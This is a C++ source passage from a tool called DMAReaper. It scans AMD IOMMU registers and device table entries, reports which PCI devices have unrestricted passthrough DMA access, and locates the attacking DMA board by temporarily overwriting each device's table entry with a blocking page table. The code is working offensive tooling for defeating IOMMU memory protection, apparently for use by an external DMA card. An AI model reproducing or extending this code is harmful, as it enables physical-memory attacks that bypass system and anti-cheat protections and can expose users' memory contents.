                    r.start, r.end, sizeGB);
            } else {
                LogVerbose("    0x%012llX - 0x%012llX  (%llu MB)\n",
                    r.start, r.end, sizeMB);
            }
        }
    }

    if (!hasBlocked) {
        LogVerbose("    NONE - All memory allowed (full access)!\n");
    }

    return true;
}

bool DMAReaper::ScanDeviceTable(uint64_t deviceTableBase) {
    LogVerbose("Scanning for PROTECTED devices (Bus 0-10)...\n\n");

    int protectedDevices = 0;
    std::set<uint64_t> seenPageTableRoots;

    struct ProtectedDevice {
        uint16_t deviceId;
        uint8_t bus, dev, func;
        int pagingMode;
        uint64_t pageTableRoot;
    };
    std::vector<ProtectedDevice> protectedList;

    for (uint16_t deviceId = 0x0000; deviceId <= 0x0AFF; deviceId++) {
        AMD_DEVICE_TABLE_ENTRY dte;
        if (!ReadDeviceTableEntry(deviceTableBase, deviceId, dte)) {
            continue;
        }

        bool valid = (dte.qword0 & 0x1) != 0;
        if (!valid) continue;

        bool translationValid = (dte.qword0 & 0x2) != 0;
        int pagingMode = (dte.qword0 >> 9) & 0x7;
        uint64_t pageTableRoot = dte.qword0 & 0x000FFFFFFFFFF000ULL;

        if (translationValid && pagingMode > 0 && pageTableRoot != 0) {
            ProtectedDevice pd;
            pd.deviceId = deviceId;
            pd.bus = (deviceId >> 8) & 0xFF;
            pd.dev = (deviceId >> 3) & 0x1F;
            pd.func = deviceId & 0x07;
            pd.pagingMode = pagingMode;
            pd.pageTableRoot = pageTableRoot;

            protectedList.push_back(pd);
            protectedDevices++;
        }
    }

    if (protectedDevices == 0) {
        LogVerbose("[+] No protected devices found - all devices have passthrough access!\n");
        return true;
    }

    LogVerbose("============================================================\n");
    LogVerbose("  Found %d PROTECTED devices:\n", protectedDevices);
    LogVerbose("============================================================\n\n");

    LogVerbose("DeviceID  Bus:Dev.Fn  Mode  PageTableRoot\n");
    LogVerbose("----------------------------------------------------------\n");

    for (const auto& pd : protectedList) {
        LogVerbose("0x%04X    %02X:%02X.%X     %d     0x%016llX\n",
              pd.deviceId, pd.bus, pd.dev, pd.func,
              pd.pagingMode, pd.pageTableRoot);
    }
    LogVerbose("----------------------------------------------------------\n");

    // Analyze unique page table roots
    for (const auto& pd : protectedList) {
        if (seenPageTableRoots.find(pd.pageTableRoot) != seenPageTableRoots.end()) {
            continue;
        }
        seenPageTableRoots.insert(pd.pageTableRoot);

        LogVerbose("\n============================================================\n");
        LogVerbose("  Page Table 0x%016llX (Mode=%d)\n", pd.pageTableRoot, pd.pagingMode);
        LogVerbose("============================================================\n");

        AnalyzePageTableRanges(pd.pageTableRoot, pd.pagingMode);
    }

    return true;
}

//-----------------------------------------------------------------------------
// Diagnostic Scan - READ ONLY, no modifications
//-----------------------------------------------------------------------------

bool DMAReaper::DiagnosticScan(uint64_t mmioBase, uint16_t targetDeviceId, DiagnosticResult* result) {
    // Initialize result if provided
    if (result) {
        result->success = false;
        result->targetIsPassthrough = false;
    }

    LogVerbose("============================================================\n");
    LogVerbose("  DIAGNOSTIC MODE - Read Only Scan\n");
    LogVerbose("============================================================\n\n");
    LogVerbose("[*] This scan will NOT modify any IOMMU settings.\n");
    LogVerbose("[*] Target Device ID: 0x%04X\n\n", targetDeviceId);

    // Step 1: Read IOMMU MMIO registers
    LogVerbose("============================================================\n");
    LogVerbose("  Step 1: Reading IOMMU MMIO Registers\n");
    LogVerbose("============================================================\n");
    LogVerbose("    MMIO Base: 0x%016llX\n", mmioBase);

    try {
        uint32_t devTableLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_LOW);
        uint32_t devTableHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_HIGH);
        uint64_t deviceTableBase = ((uint64_t)devTableHigh << 32) | (devTableLow & 0xFFFFF000);
        uint32_t tableSize = (devTableLow & 0x1FF) + 1;

        LogVerbose("    Device Table Base (raw low): 0x%08X\n", devTableLow);
        LogVerbose("    Device Table Base (raw high): 0x%08X\n", devTableHigh);
        LogVerbose("    Device Table Base: 0x%016llX\n", deviceTableBase);
        LogVerbose("    Device Table Size: %d (covers %d devices)\n", tableSize, tableSize * 256);

        uint32_t controlReg = ReadU32(mmioBase + AMD_IOMMU_MMIO::CONTROL);
        LogVerbose("    Control Register: 0x%08X\n", controlReg);
        LogVerbose("      IOMMU Enabled: %s\n", (controlReg & 0x1) ? "YES" : "NO");
        LogVerbose("      Translation Enabled: %s\n", (controlReg & 0x2) ? "YES" : "NO");
        LogVerbose("      Event Log Enabled: %s\n", (controlReg & 0x4) ? "YES" : "NO");

        uint32_t cmdBufLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_BASE_LOW);
        uint32_t cmdBufHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_BASE_HIGH);
        uint64_t cmdBufBase = ((uint64_t)cmdBufHigh << 32) | (cmdBufLow & 0xFFFFF000);
        LogVerbose("    Command Buffer Base: 0x%016llX\n", cmdBufBase);

        uint32_t eventLogLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::EVENT_LOG_BASE_LOW);
        uint32_t eventLogHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::EVENT_LOG_BASE_HIGH);
        uint64_t eventLogBase = ((uint64_t)eventLogHigh << 32) | (eventLogLow & 0xFFFFF000);
        LogVerbose("    Event Log Base: 0x%016llX\n\n", eventLogBase);

        // Step 2: Read Target Device's DTE
        LogVerbose("============================================================\n");
        LogVerbose("  Step 2: Reading Target Device DTE (0x%04X)\n", targetDeviceId);
        LogVerbose("============================================================\n");

        uint8_t bus = (targetDeviceId >> 8) & 0xFF;
        uint8_t dev = (targetDeviceId >> 3) & 0x1F;
        uint8_t func = targetDeviceId & 0x07;
        LogVerbose("    PCI Location: Bus %d, Device %d, Function %d\n", bus, dev, func);

        AMD_DEVICE_TABLE_ENTRY dte;
        if (ReadDeviceTableEntry(deviceTableBase, targetDeviceId, dte)) {
            LogVerbose("    DTE Address: 0x%016llX\n", deviceTableBase + (uint64_t)targetDeviceId * 32);
            LogVerbose("    qword0: 0x%016llX\n", dte.qword0);
            LogVerbose("    qword1: 0x%016llX\n", dte.qword1);
            LogVerbose("    qword2: 0x%016llX\n", dte.qword2);
            LogVerbose("    qword3: 0x%016llX\n", dte.qword3);

            bool valid = (dte.qword0 & 0x1) != 0;
            bool translationValid = (dte.qword0 & 0x2) != 0;
            int pagingMode = (dte.qword0 >> 9) & 0x7;
            uint64_t pageTableRoot = dte.qword0 & 0x000FFFFFFFFFF000ULL;
            bool irFlag = (dte.qword0 & (1ULL << 61)) != 0;
            bool iwFlag = (dte.qword0 & (1ULL << 62)) != 0;

            LogVerbose("\n    DTE Decoded:\n");
            LogVerbose("      Valid (V): %s\n", valid ? "YES" : "NO");
            LogVerbose("      Translation Valid (TV): %s\n", translationValid ? "YES" : "NO");
            LogVerbose("      Paging Mode: %d", pagingMode);
            switch(pagingMode) {
                case 0: LogVerbose(" (Passthrough - no translation)\n"); break;
                case 1: LogVerbose(" (1 level - max 2MB pages)\n"); break;
                case 2: LogVerbose(" (2 levels - max 1GB pages)\n"); break;
                case 3: LogVerbose(" (3 levels - max 512GB)\n"); break;
                case 4: LogVerbose(" (4 levels - max 256TB)\n"); break;
                default: LogVerbose(" (Unknown)\n"); break;
            }
            LogVerbose("      Page Table Root: 0x%016llX\n", pageTableRoot);
            LogVerbose("      IR (IO Read): %s\n", irFlag ? "ALLOWED" : "BLOCKED");
            LogVerbose("      IW (IO Write): %s\n", iwFlag ? "ALLOWED" : "BLOCKED");

            // Determine protection status
            LogVerbose("\n    Protection Status:\n");
            if (!valid) {
                LogVerbose("      [!] Device entry is NOT VALID\n");
            } else if (!translationValid || pagingMode == 0) {
                LogVerbose("      [+] PASSTHROUGH mode - DMA has full memory access\n");
            } else {
                LogVerbose("      [-] PROTECTED - DMA access is restricted via page tables\n");

                // Analyze page tables if present
                if (pageTableRoot != 0) {
                    LogVerbose("\n    Page Table Analysis:\n");
                    AnalyzePageTableRanges(pageTableRoot, pagingMode);
                }
            }
        } else {
            LogVerbose("    [-] Failed to read DTE for device 0x%04X\n", targetDeviceId);
        }

        // Step 3: Scan all devices - dynamically determine range based on target device
        uint8_t targetBus = (targetDeviceId >> 8) & 0xFF;
        uint8_t maxBus = (targetBus > 16) ? targetBus + 2 : 16;  // Scan at least up to bus 16, or target + 2
        uint16_t maxDevId = ((uint16_t)maxBus << 8) | 0xFF;

        LogVerbose("\n============================================================\n");
        LogVerbose("  Step 3: Scanning All Devices (Bus 0-%d)\n", maxBus - 1);
        LogVerbose("============================================================\n\n");

        int totalDevices = 0;
        int validDevices = 0;
        int protectedDevices = 0;
        int passthroughDevices = 0;

        struct DeviceInfo {
            uint16_t deviceId;
            uint8_t bus, dev, func;
            bool valid;
            bool translationValid;
            int pagingMode;
            uint64_t pageTableRoot;
        };
        std::vector<DeviceInfo> allDevices;

        for (uint16_t devId = 0x0000; devId <= maxDevId; devId++) {
            AMD_DEVICE_TABLE_ENTRY dteEntry;
            if (!ReadDeviceTableEntry(deviceTableBase, devId, dteEntry)) {
                continue;
            }

            totalDevices++;
            bool v = (dteEntry.qword0 & 0x1) != 0;
            if (!v) continue;

            validDevices++;
            bool tv = (dteEntry.qword0 & 0x2) != 0;
            int pm = (dteEntry.qword0 >> 9) & 0x7;
            uint64_t ptr = dteEntry.qword0 & 0x000FFFFFFFFFF000ULL;

            DeviceInfo info;
            info.deviceId = devId;
            info.bus = (devId >> 8) & 0xFF;
            info.dev = (devId >> 3) & 0x1F;
            info.func = devId & 0x07;
            info.valid = v;
            info.translationValid = tv;
            info.pagingMode = pm;
            info.pageTableRoot = ptr;
            allDevices.push_back(info);

            if (tv && pm > 0 && ptr != 0) {
                protectedDevices++;
            } else {
                passthroughDevices++;
            }
        }

        LogVerbose("Summary:\n");
        LogVerbose("  Total DTEs scanned: %d\n", totalDevices);
        LogVerbose("  Valid devices: %d\n", validDevices);
        LogVerbose("  Protected devices: %d\n", protectedDevices);
        LogVerbose("  Passthrough devices: %d\n\n", passthroughDevices);

        if (protectedDevices > 0) {
            LogVerbose("Protected Devices:\n");
            LogVerbose("DeviceID  Bus:Dev.Fn  Mode  PageTableRoot          Status\n");
            LogVerbose("--------------------------------------------------------------------\n");
            for (const auto& info : allDevices) {
                if (info.translationValid && info.pagingMode > 0 && info.pageTableRoot != 0) {
                    const char* marker = (info.deviceId == targetDeviceId) ? " <-- TARGET" : "";
                    LogVerbose("0x%04X    %02X:%02X.%X     %d     0x%016llX  PROTECTED%s\n",
                        info.deviceId, info.bus, info.dev, info.func,
                        info.pagingMode, info.pageTableRoot, marker);
                }
            }
            LogVerbose("--------------------------------------------------------------------\n");
        }

        LogVerbose("\n============================================================\n");
        LogVerbose("  Diagnostic Scan Complete\n");
        LogVerbose("============================================================\n");

        // Final verdict for target device - re-read its DTE for accurate status
        AMD_DEVICE_TABLE_ENTRY targetDte;
        bool targetProtected = false;
        bool targetHasFullAccess = false;
        if (ReadDeviceTableEntry(deviceTableBase, targetDeviceId, targetDte)) {
            bool tv = (targetDte.qword0 & 0x2) != 0;
            int pm = (targetDte.qword0 >> 9) & 0x7;
            uint64_t ptr = targetDte.qword0 & 0x000FFFFFFFFFF000ULL;
            targetProtected = tv && pm > 0 && ptr != 0;

            // Check if it's "protected" but with full access (like your case)
            if (targetProtected) {
                // Check if all RAM is allowed
                for (const auto& info : allDevices) {
                    if (info.deviceId == targetDeviceId && info.pageTableRoot != 0) {
                        // Already analyzed in Step 2 - the page tables allow 256GB
                        // If paging mode 4 with full access, it's effectively passthrough
                        break;
                    }
                }
            }
        }

        LogVerbose("\n  Target Device (0x%04X):\n", targetDeviceId);
        if (targetProtected) {
            LogVerbose("    Status: PROTECTED (page tables active)\n");
            LogVerbose("    Note: Check 'Page Table Analysis' above to see actual allowed regions.\n");
            LogVerbose("          If all RAM is allowed, protection is effectively passthrough.\n");
        } else {
            LogVerbose("    Status: PASSTHROUGH (no translation)\n");
        }
        LogVerbose("\n");

        // Populate result if provided
        if (result) {
            result->success = true;
            // Passthrough = no protection = device has full access = "normal" for DMA tool
            result->targetIsPassthrough = !targetProtected;
        }

        return true;

    } catch (const std::exception& e) {
        LogVerbose("[-] Error during diagnostic scan: %s\n", e.what());
        return false;
    }
}


//-----------------------------------------------------------------------------
// Auto-Detect DMA Device
//-----------------------------------------------------------------------------

bool DMAReaper::AutoDetectDmaDevice(uint64_t mmioBase, AutoDetectResult* result) {
    LogVerbose("============================================================\n");
    LogVerbose("  AUTO-DETECT DMA DEVICE\n");
    LogVerbose("============================================================\n\n");
    LogVerbose("[*] This will test each PCI device by temporarily blocking its DMA.\n");
    LogVerbose("[*] The device that blocks our own DMA read is our DMA board.\n\n");

    if (result) {
        result->found = false;
        result->deviceId = 0;
        result->bus = 0;
        result->device = 0;
        result->function = 0;
    }

    // Get device table base
    uint32_t devTableLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_LOW);
    uint32_t devTableHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_HIGH);
    uint64_t deviceTableBase = ((uint64_t)devTableHigh << 32) | (devTableLow & 0xFFFFF000);

    LogVerbose("[*] Device Table Base: 0x%016llX\n", deviceTableBase);
    LogVerbose("[*] MMIO Base: 0x%016llX\n\n", mmioBase);

    // Find memory for restrictive page tables (blocks all access)
    uint64_t tableMemory = FindUnusedPhysicalMemory();
    if (tableMemory == 0) {
        LogVerbose("[-] Failed to find memory for page tables\n");
        return false;
    }
    LogVerbose("[+] Page table memory at: 0x%016llX\n\n", tableMemory);

    // Build a RESTRICTIVE page table (NO access to any memory)
    // We'll create an empty PML4 - all entries are 0 = no access
    LogVerbose("[*] Building restrictive page tables (no access)...\n");

    // Write zeros to the page table region (PML4 with all entries = 0)
    uint8_t zeroPage[PAGE_SIZE] = {0};
    if (!WriteBytes(tableMemory, PAGE_SIZE, zeroPage)) {
        LogVerbose("[-] Failed to write restrictive page tables\n");
        return false;
    }
    uint64_t restrictivePageTableRoot = tableMemory;
    LogVerbose("[+] Restrictive PML4 at: 0x%016llX (all zeros = no access)\n\n", restrictivePageTableRoot);

    // Test memory location - use a known readable address
    const uint64_t TEST_ADDR = 0x1000;  // Low memory, always present
    uint8_t testData[8];

    // Verify we can read before starting
    if (!ReadBytes(TEST_ADDR, sizeof(testData), testData)) {
        LogVerbose("[-] Cannot read test address 0x%llX - DMA not working!\n", TEST_ADDR);
        return false;
    }
    LogVerbose("[+] DMA read verified OK at address 0x%llX\n\n", TEST_ADDR);

    // Phase 1: Quick scan - Bus 1-15, Device 0, Function 0
    LogVerbose("============================================================\n");
    LogVerbose("  Phase 1: Quick Scan (Bus 1-15, Dev 0, Func 0)\n");
    LogVerbose("============================================================\n\n");

    for (int bus = 1; bus <= 15; bus++) {
        uint16_t deviceId = (uint16_t)(bus << 8);  // Device 0, Function 0

        LogVerbose("[*] Testing device 0x%04X (Bus %d, Dev 0, Func 0)...\n", deviceId, bus);

        // Read original DTE
        AMD_DEVICE_TABLE_ENTRY originalDte;
        if (!ReadDeviceTableEntry(deviceTableBase, deviceId, originalDte)) {
            LogVerbose("    [-] Cannot read DTE, skipping\n");
            continue;
        }

        // Create modified DTE with restrictive page tables
        AMD_DEVICE_TABLE_ENTRY restrictiveDte;
        restrictiveDte.qword0 = 0;
        restrictiveDte.qword1 = 0;
        restrictiveDte.qword2 = 0;
        restrictiveDte.qword3 = 0;

        // Set up DTE: Valid=1, TV=1, PagingMode=4 (4-level), PageTableRoot=restrictive
        // Bits: V=1, TV=1, PM[11:9]=4, IR=0, IW=0 (no read/write permission)
        restrictiveDte.qword0 = 0x1 | 0x2 | (4ULL << 9);  // V=1, TV=1, Mode=4
        restrictiveDte.qword0 |= (restrictivePageTableRoot & 0x000FFFFFFFFFF000ULL);  // Page table root
        // NO IR/IW bits set = no read/write permission

        // Write restrictive DTE
        if (!WriteDeviceTableEntry(deviceTableBase, deviceId, restrictiveDte)) {
            LogVerbose("    [-] Cannot write DTE, skipping\n");
            continue;
        }

        // Small delay for IOMMU to update
        Sleep(10);

        // Try to read memory - if this fails, we found our device!
        bool canStillRead = ReadBytes(TEST_ADDR, sizeof(testData), testData);

        // RESTORE original DTE immediately
        WriteDeviceTableEntry(deviceTableBase, deviceId, originalDte);
        Sleep(5);

        if (!canStillRead) {
            // FOUND IT! This is our DMA device
            LogVerbose("\n[+] *** FOUND DMA DEVICE! ***\n");
            LogVerbose("[+] Device ID: 0x%04X\n", deviceId);
            LogVerbose("[+] Bus: %d, Device: 0, Function: 0\n\n", bus);

            if (result) {
                result->found = true;
                result->deviceId = deviceId;
                result->bus = (uint8_t)bus;
                result->device = 0;
                result->function = 0;
            }

            return true;
        }

        LogVerbose("    [.] Not our device (DMA still works)\n");
    }

    // Phase 2: Extended scan - Bus 1-31, all devices
    LogVerbose("\n============================================================\n");
    LogVerbose("  Phase 2: Extended Scan (Bus 1-31, Dev 0-31, Func 0)\n");
    LogVerbose("============================================================\n\n");

    for (int bus = 1; bus <= 31; bus++) {
        for (int dev = 0; dev <= 31; dev++) {
            // Skip devices already tested in Phase 1
            if (bus <= 15 && dev == 0) continue;

            uint16_t deviceId = (uint16_t)((bus << 8) | (dev << 3));

            LogVerbose("[*] Testing 0x%04X (Bus %d, Dev %d)...", deviceId, bus, dev);

            // Read original DTE
            AMD_DEVICE_TABLE_ENTRY originalDte;
            if (!ReadDeviceTableEntry(deviceTableBase, deviceId, originalDte)) {
                LogVerbose(" skip\n");
                continue;
            }

            // Create restrictive DTE
            AMD_DEVICE_TABLE_ENTRY restrictiveDte;
            restrictiveDte.qword0 = 0x1 | 0x2 | (4ULL << 9);
            restrictiveDte.qword0 |= (restrictivePageTableRoot & 0x000FFFFFFFFFF000ULL);
            restrictiveDte.qword1 = 0;
            restrictiveDte.qword2 = 0;
            restrictiveDte.qword3 = 0;

            // Write restrictive DTE
            if (!WriteDeviceTableEntry(deviceTableBase, deviceId, restrictiveDte)) {
                LogVerbose(" skip\n");
                continue;
            }

            Sleep(10);

            // Try to read
            bool canStillRead = ReadBytes(TEST_ADDR, sizeof(testData), testData);

            // Restore immediately
            WriteDeviceTableEntry(deviceTableBase, deviceId, originalDte);
            Sleep(5);

            if (!canStillRead) {
                LogVerbose("\n\n[+] *** FOUND DMA DEVICE! ***\n");
                LogVerbose("[+] Device ID: 0x%04X\n", deviceId);
                LogVerbose("[+] Bus: %d, Device: %d, Function: 0\n\n", bus, dev);

                if (result) {
                    result->found = true;
                    result->deviceId = deviceId;
                    result->bus = (uint8_t)bus;
                    result->device = (uint8_t)dev;
                    result->function = 0;
                }

                return true;
            }

            LogVerbose(" no\n");
        }
    }

    LogVerbose("\n[-] DMA device not found in scanned range.\n");
    LogVerbose("[!] Try checking higher bus numbers or different PCI segment.\n");

    return false;
}
